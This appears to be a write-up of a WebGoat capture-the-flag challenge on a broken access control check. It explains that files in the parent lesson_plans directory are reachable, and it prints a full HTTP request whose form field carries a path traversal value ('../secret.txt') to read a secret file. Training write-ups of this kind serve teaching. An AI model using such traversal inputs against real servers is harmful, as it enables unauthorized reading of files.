# challenge2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-65CA1B571284BD94`
> Repository: mzet-/ctf-writeups
> Original path: hacking-lab.com/webgoat/challenge2.md
> Source: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/hacking-lab.com/webgoat/challenge2.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

Access control mechanism is only implemented for /var/lib/tomcat6/webapps/ROOT/lesson_plans/English directory. It allows access to files from the list and denies access for all other files (from that directory). However (as showed in 'Exploitation' paragraph below) there is no real access control for parent direcotry (lesson_plans/) so user can access files from that direcotry.

## Concept

Access control mechanism is only implemented for /var/lib/tomcat6/webapps/ROOT/lesson_plans/English directory. It allows access to files from the list and denies access for all other files (from that directory). However (as showed in 'Exploitation' paragraph below) there is no real access control for parent direcotry (lesson_plans/) so user can access files from that direcotry.

## Objective

Reproduce the documented solution for challenge2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation:

## Tools

file

## Phases

### exploitation: Exploitation:

I used "Live HTTP headers" add-on for Firefox to solve this level. Here's my HTTP request that gave me access to /var/lib/tomcat6/webapps/ROOT/lesson_plans/secret.txt file:

Documented artifact:
Host: webgoat.hacking-lab.com
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:30.0) Gecko/20100101 Firefox/30.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate
DNT: 1
Referer: http://webgoat.hacking-lab.com/attack?Screen=57&menu=200
Cookie: JSESSIONID=03720BE9C23566001E524C889638B7EE
Connection: keep-alive
Content-Type: application/x-www-form-urlencoded
Content-Length: 35

File=../secret.txt&SUBMIT=View+File

## Source

- Repository: `mzet-/ctf-writeups`
- Path: `hacking-lab.com/webgoat/challenge2.md`
- Commit: `064909ec5c7f2efd92b7d3a78744dddf7d91b8af`
- URL: https://github.com/mzet-/ctf-writeups/blob/064909ec5c7f2efd92b7d3a78744dddf7d91b8af/hacking-lab.com/webgoat/challenge2.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
